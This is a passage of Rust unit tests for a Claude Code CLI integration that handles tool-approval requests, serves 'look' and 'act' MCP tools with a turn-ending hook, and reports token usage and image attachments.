        let ask = json!({"type": "control_request", "request_id": "r", "request": {"subtype": "can_use_tool", "tool_name": "Bash", "input": {"command": command}}});
        let step = Claude::default().line(&ask.to_string());
        assert!(matches!(&step.events[0], BrainEvent::ApprovalRequest { detail, .. } if *detail == command), "{:?}", step.events);
    }

    /// Hand-written after the shapes in the plan's reference scripts (Claude Code 2.1.357).
    #[test]
    fn the_two_tools_are_served_over_the_pipe_and_a_successful_act_ends_the_turn() {
        let mut claude = Claude::new(true);
        let sent = |step: &Step| -> Vec<Value> { step.writes.iter().map(|w| serde_json::from_str(w).unwrap()).collect() };
        let init = sent(&claude.init());
        assert_eq!(init[0]["request"]["hooks"]["PostToolUse"][0]["matcher"], "mcp__canopy__act");
        assert!(claude.command(BrainCommand::SendUser("tile".into())).writes.is_empty(), "held until the CLI has the tools");
        let mcp = |id: &str, message: Value| json!({"type": "control_request", "request_id": id, "request": {"subtype": "mcp_message", "server_name": "canopy", "message": message}}).to_string();
        let hello = sent(&claude.line(&mcp("m1", json!({"jsonrpc": "2.0", "id": 0, "method": "initialize", "params": {"protocolVersion": "2025-11-25"}}))));
        assert_eq!(hello[0]["response"]["response"]["mcp_response"]["result"]["protocolVersion"], "2025-11-25");
        let list = sent(&claude.line(&mcp("m2", json!({"jsonrpc": "2.0", "id": 1, "method": "tools/list"}))));
        let tools = list[0]["response"]["response"]["mcp_response"]["result"]["tools"].as_array().unwrap();
        assert_eq!(tools.iter().map(|t| t["name"].as_str().unwrap()).collect::<Vec<_>>(), ["look", "act"]);
        assert_eq!(list[1]["message"]["content"], "tile", "then the held message goes");

        let hook = json!({"type": "control_request", "request_id": "h1", "request": {"subtype": "hook_callback", "callback_id": AFTER_ACT}}).to_string();
        let act = |claude: &mut Claude, ok: bool, end: bool| {
            let step = claude.line(&mcp("m3", json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "act", "arguments": {"actions": []}}})));
            let [BrainEvent::Tool { id, tool: Tool::Act, .. }] = step.events.as_slice() else { panic!("{:?}", step.events) };
            assert!(step.writes.is_empty(), "the reply is held until Canopy has run it");
            let reply = sent(&claude.command(BrainCommand::ToolReply { id: id.clone(), reply: ToolReply { text: "r".into(), ok, end, image: None } }));
            let result = &reply[0]["response"]["response"]["mcp_response"];
            assert_eq!((result["id"].as_u64(), result["result"]["isError"].as_bool()), (Some(2), Some(!ok)));
            sent(&claude.line(&hook))[0]["response"]["response"].clone()
        };
        assert_eq!(act(&mut claude, true, true)["continue"], false);
        assert_eq!(act(&mut claude, false, false), json!({}), "a failure lets the model explain");
        assert_eq!(act(&mut claude, true, false), json!({}), "after_action = reply, or then = continue");
        // A success after a failure in the same turn does not end it; the next turn is its own.
        assert_eq!(act(&mut claude, true, true), json!({}));
        claude.line(&json!({"type": "result", "subtype": "success", "is_error": false, "usage": {}}).to_string());
        assert_eq!(act(&mut claude, true, true)["continue"], false);
    }

    #[test]
    fn our_tools_draw_no_chips_and_ask_no_approval() {
        let mut claude = Claude::new(true);
        let call = json!({"type": "assistant", "parent_tool_use_id": null, "message": {"content": [{"type": "tool_use", "id": "t1", "name": "mcp__canopy__act", "input": {}}]}});
        let result = json!({"type": "user", "parent_tool_use_id": null, "message": {"content": [{"type": "tool_result", "tool_use_id": "t1", "content": "done"}]}});
        assert!(claude.line(&call.to_string()).events.is_empty() && claude.line(&result.to_string()).events.is_empty());
        let ask = json!({"type": "control_request", "request_id": "r", "request": {"subtype": "can_use_tool", "tool_name": "mcp__canopy__look", "input": {}}});
        let step = claude.line(&ask.to_string());
        assert!(step.events.is_empty() && step.writes[0].contains("\"allow\""));
    }

    #[test]
    fn each_model_call_reports_its_own_usage() {
        let mut claude = Claude::default();
        let event = |e: Value| json!({"type": "stream_event", "parent_tool_use_id": null, "event": e}).to_string();
        assert!(claude.line(&event(json!({"type": "message_start", "message": {"usage": {"input_tokens": 3, "output_tokens": 1, "cache_read_input_tokens": 900}}}))).events.is_empty());
        assert_eq!(claude.line(&event(json!({"type": "message_delta", "usage": {"output_tokens": 42}}))).events,
            [BrainEvent::ModelCall(TokenUsage { input: 3, output: 42, cache_read: 900, cache_write: 0, window: 0, turn_total: 0 })]);
    }

    #[test]
    fn attached_files_go_as_content_blocks() {
        let files = vec![super::files::Part::Image { mime: "image/png", data: vec![1, 2, 3], path: None }];
        let line = Claude::default().command(BrainCommand::SendUser(Prompt { text: "look".into(), files })).writes.remove(0);
        let content = serde_json::from_str::<Value>(&line).unwrap()["message"]["content"].clone();
        assert_eq!(content[0], json!({"type": "image", "source": {"type": "base64", "media_type": "image/png", "data": "AQID"}}));
        assert_eq!(content[1], json!({"type": "text", "text": "look"}));
    }
}
